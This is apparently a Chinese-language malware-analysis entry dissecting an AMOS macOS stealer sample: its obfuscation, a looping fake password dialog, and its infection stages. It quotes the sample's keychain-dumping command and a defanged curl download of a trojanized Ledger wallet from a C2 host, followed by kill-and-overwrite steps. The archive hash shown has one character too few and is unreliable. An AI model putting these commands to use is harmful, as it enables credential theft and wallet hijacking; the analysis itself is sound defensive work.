# [sample] AMOS_RandomizedAppleScript_397ee604（20 位随机标识符混淆的 AMOS 编译型 AppleScript 窃密载荷剖析）

* **攻击类型**：密码框诱导 · 混淆型编译态 AppleScript 假应用助手密码框与多维凭据/钱包替换窃密
* **活跃时间与地区**：2025–2026（MalwareBazaar 捕获） · 面向 macOS 终端用户 · 关联定量指标为内层核心载荷 `37,122` 字节编译型 `.scpt` 脚本
* **涉事软件与样本**：
  * **伪装提示与替换目标**：假冒 `"Required Application Helper"` 索密弹窗；远程替换本地 `/Applications` 下的 `Ledger Live` 钱包应用（投递 `ledger.zip`）
  * **恶意家族与文件形态**：`AMOS (AtomicStealer)` · 编译型 AppleScript（magic `osas`，内层提取名 `397ee604_397ee604eb5e20905605c9418838aadccbbbfe6a15fc9146442333cfc1516273.scpt`，归档记录曾用名 `clickfix.scpt`） · 无代码签名
  * **样本哈希**：
    * 核心 `.scpt` 载荷 SHA-256：`397ee604eb5e20905605c9418838aadccbbbfe6a15fc9146442333cfc1516273`
    * 原压缩归档 SHA-256：`ea811f53c1064e6e00df41e49b60bcddddf4b8de1e11c9615c0105fe12a54c4`
  * **关联归档与本地路径**：
    * `样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/AMOS_397ee604eb5e_397ee604eb5e20905605c9418838aadccbbbfe6a15fc9146442333cfc1516273.zip`
    * `样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/AMOS_397ee604eb5e2090.scpt`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：接触与引流（ClickFix / 假应用引导落地）

* **行为序列与强迫交互**：
  1. 样本（归档档案记录曾用文件名 `clickfix.scpt`）经 AMOS ClickFix 分发页、假应用安装包或诱导页面落地至受害者设备，用户打开或通过终端/脚本执行器触发 `osascript` 运行该 37.1 KB 的编译型 AppleScript 载荷。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 2：动态脚本拼接与标识符混淆规避

* **行为序列与强迫交互**：
  1. 脚本利用自动化混淆器将所有函数名、变量与参数替换为 20 位字符标识符（由 1 位类型前缀 `f`/`v`/`p` 加上 19 位随机数字构成，如 `f6683471307722975187`、`p7538807408459727334`）。
  2. 运行时通过 `& return &` 逐行拼接脚本字符串，送入 `osascript -e 'run script ...'` 动态解释执行，借助 `do shell script` 调用系统命令行与文件读写函数（`mkdir -p`、`open for access`、`read`）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：端内强迫交互与假应用助手密码框诱骗

* **行为序列与强迫交互**：
  1. 脚本调用原生 AppleScript `display dialog` 弹出带有隐式输入（`hidden answer`）的模态密码对话框，冒充必需的应用助手或系统配置验证索取设备登录密码。
  2. 收到用户输入后，脚本立即调用 `dscl . authonly` 在本地进行口令活体验密；若用户取消或密码校验未通过，则循环重弹提示框迫使用户输入真实设备口令。
* **真实诱骗原话 / 界面文案**：

> **【假应用助手密码框文案（样本字节提取原串）】**
> * `"Required Application Helper[.] Please enter device pas..."`（直译：「需要应用助手。请输入设备密码…」）

![阶段 3 实景 1（本机 macOS 15.8.3 Sequoia 真机 AI 交互实拍）：动态拼接 `osascript` 执行后弹出剥离 `Cancel` 取消按钮、仅含蓝色 `Continue` 按钮与黄色警告图标的 `Application wants to install helper` 假密码框](../../../../assets/samples/macos/397ee604eb5e_sequoia_ai_step1.png)

![阶段 3 实景 2（本机 macOS 15.8.3 Sequoia 真机 AI 交互实拍）：输入错误测试口令 `wrong123` 回车后，`dscl . authonly` 校验失败立即原位重弹完全相同的假密码框（随后实测按 `Esc` 键亦无法关闭退出，形成无取消出口死循环）](../../../../assets/samples/macos/397ee604eb5e_sequoia_ai_step2.png)

#### 阶段 4：钥匙串窃密、钱包应用木马化替换与外传

* **行为序列与强迫交互**：
  1. 脚本通过 `security 2>&1 > /dev/null find-generic-password -ga 'Chrome'` 及钥匙串访问命令窃取 Chrome 与系统钥匙串凭据，同时遍历收集浏览器与加密钱包数据。
  2. 字节级字符串证实脚本包含远程拉取与替换正版加密钱包的行为：先执行 `curl hxxp://<运行时变量>/otherassets/ledger[.]zip` 下载伪造钱包包，随后执行 `pkill 'Ledger Live'` 强杀正在运行的正版客户端，并执行 `unzip /tmp/ledger[.]zip -d /Applications` 覆盖替换 `/Applications` 目录下的 `Ledger Live` 应用（具体 C2 域名由运行时变量拼接，静态串未明文硬编码）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **编译态结构与混淆特征**：解包内层实样 `397ee604_...scpt` 为 `37,122` 字节编译型 AppleScript（magic 为 `osas`，非纯文本源脚本）。标识符全部经自动化替换为 `1 位前缀 (f/v/p) + 19 位数字` 的 20 字符随机串（如 `f6683471307722975187(p7538807408459727334)`、`f5514001053103614489`），并通过字符串反序截取最后一个 `/` 的辅助函数（`f7532721802067955932`、`f4294799967762003810`）处理路径。
* **关键实证命令与明文串锚点**：
  * 动态执行入口：`osascript -e 'run script ... on f6683471307722975187(p7538807408459727334)'` 及 `do shell script`、`mkdir -p`、`open for access`/`read`。
  * 假弹窗与本地验密：`display dialog` 含 `"Required Application Helper[.] Please enter device pas..."` 提示串，配合 `dscl . authonly` 本地校验口令。
  * 钥匙串窃取与钱包替换：`security 2>&1 > /dev/null find-generic-password -ga 'Chrome'`、`curl hxxp://<运行时变量>/otherassets/ledger[.]zip`、`pkill 'Ledger Live'`、`unzip /tmp/ledger[.]zip -d /Applications`。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：暂无新增独立外部网页报告（本篇为在野单包实样逆向剖析，关联母事件：`wiki/[密码框诱导] Credential Phishing/[事件] Atomic macOS Stealer AMOS 2025演进新增持久化后门与ClickFix分发.md`）。
* **真实下载样本**：
  * 来源池：`MalwareBazaar`（捕获时间 `2025–2026`）
  * 完整 SHA-256：`397ee604eb5e20905605c9418838aadccbbbfe6a15fc9146442333cfc1516273`（归档 SHA-256：`ea811f53c1064e6e00df41e49b60bcddddf4b8de1e11c9615c0105fe12a54c4`）
  * 本地归档路径：
    * `样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/AMOS_397ee604eb5e_397ee604eb5e20905605c9418838aadccbbbfe6a15fc9146442333cfc1516273.zip`
    * `样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/AMOS_397ee604eb5e2090.scpt`
